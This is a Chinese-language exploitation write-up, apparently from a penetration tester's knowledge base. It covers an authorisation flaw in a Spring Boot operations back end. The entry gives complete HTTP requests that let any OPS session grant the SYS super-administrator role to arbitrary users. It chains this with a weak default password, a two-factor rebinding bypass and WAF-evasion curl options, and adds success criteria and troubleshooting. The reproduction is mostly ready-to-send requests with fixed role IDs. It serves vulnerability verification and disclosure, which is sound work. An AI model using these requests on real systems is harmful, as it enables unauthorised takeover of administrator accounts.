# Spring Boot OPS 后台 user/allot_roles 越权授予 SYS 超管角色

## 0. 指纹与适用面

- Spring Boot 后台，接口前缀 `/api/core/v1`，响应统一 `{"code":"200","errorMsg":"SUCCESS","data":...}`。
- 登录分 `user/login/ops`（运维中心）等入口；前端为 umi/antd-admin SPA，nginx 前置。
- 判定入口：`POST /api/core/v1/user/allot_roles`。

## 1. 前置条件

1. 任意有效 **OPS 会话 token**（来源见 KB 731：`/api/core/v1/user/login/ops` 弱口令 `admin/888888`，服务端不校验 Google 2FA 即签发管理员 token）。
2. 能提供 `googleSecret` 动态码：已完成 Google secret 改绑并自行计算 TOTP（KB 707/731 的改绑链），或直接持有当前账号动态码。
3. 目标 `userId` 可从 `user/page` 列表取得。
4. 钉对 Host/SNI：本机有 TUN/fake-IP 时 curl 必须 `--noproxy '*' --resolve <vhost>:443:<真实IP>`，否则落到 WAF 默认站。

## 2. 漏洞要点

- `allot_roles` **只校验会话与动态码**，不校验调用者与目标用户的归属/可见范围 → 任意 OPS 会话可操作任意 `userId`。
- `roleIdList` 是**整体替换**而非追加：投什么就只剩什么，目标原有角色会被覆盖/剥夺。
- 已知固定 ID（本实例）：
  - SYS 超级管理员角色：`200000000000000000`
  - OPS 运维中心角色：`100000000000000000`

## 3. 四步复现

### 3.1 基线：读目标当前角色

```http
POST /api/core/v1/user/detail/<TARGET_USER_ID> HTTP/1.1
Host: <OPS_HOST>
Authorization: <OPS_TOKEN>
Content-Type: application/json

{}
```

期望：

```json
{"code":"200","data":{...,"roleList":[{"id":"100000000000000000","name":"admin（运维中心）","kind":"OPS"}]}}
```

### 3.2 提权：授予 SYS 超管角色

```http
POST /api/core/v1/user/allot_roles HTTP/1.1
Host: <OPS_HOST>
Authorization: <OPS_TOKEN>
Content-Type: application/json

{"userId":"<TARGET_USER_ID>","kind":"SYS","roleIdList":["200000000000000000"],"googleSecret":"<TOTP_CODE>"}
```

期望 `HTTP 200 {"code":"200","errorMsg":"SUCCESS"}`。

### 3.3 回读：确认落库且是替换语义

再次 `POST /api/core/v1/user/detail/<TARGET_USER_ID>`：

```json
{"code":"200","data":{...,"roleList":[{"id":"200000000000000000","name":"admin（业务系统管理）","kind":"SYS"}]}}
```

原 OPS 角色消失 ⇒ 授予真实落库，且 `allot_roles` 为整体替换，会剥夺目标原有角色。

### 3.4 恢复（验证后必做）

```http
POST /api/core/v1/user/allot_roles HTTP/1.1
Host: <OPS_HOST>
Authorization: <OPS_TOKEN>
Content-Type: application/json

{"userId":"<TARGET_USER_ID>","kind":"OPS","roleIdList":["100000000000000000"],"googleSecret":"<TOTP_CODE>"}
```

期望 200/SUCCESS；再 `user/detail` 读回原角色。

## 4. 判据 / 证伪

**成立（两条同时）**
1. `allot_roles` → `200 / code=200 / SUCCESS`；
2. `user/detail` 读回目标 `roleList` 已变为投递的 SYS 角色（且原角色被覆盖）。

**证伪**
- `allot_roles` 返回非 200 或非 SUCCESS；
- detail 读回 roleList 未变化（可能只是前端提示成功/被网关伪造 200）；
- 目标角色被追加而非替换 → 语义不同，影响面需重新评估。

## 5. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| `code=300003` | 端点级权限不足。同一 token 对 `user/activate`、`user/modify_loginPwdOss` 也回 300003，**不代表会话失效**，换端点/换会话判断 |
| 动态码错误 | `googleSecret` 与服务器 secret 不一致或超出 30s 窗口；先完成改绑再算 |
| `kind` 与 `roleIdList` 不匹配 | 例如 kind=SYS 却投 OPS 角色 ID，角色不落库 |
| 目标 userId 不存在 | 先从 `user/page` 取有效 ID |
| 落到 WAF 404 页 | Host/SNI 未钉对，或本机代理改写了目标 |

## 6. 影响与边界

- 影响：任意 OPS 会话可把任意账号提升为 SYS 超级管理员，并覆盖其原有角色；与 2FA 改绑、弱口令登录组合后，可批量改写后台账号权限体系。
- 边界：本条只验证了"授予 + 读回 + 恢复"闭环，不产出持久后门，也不在真实账号上批量操作。
- 纪律：验证后必须恢复原角色；不要把 token、TOTP secret 写进报告正文。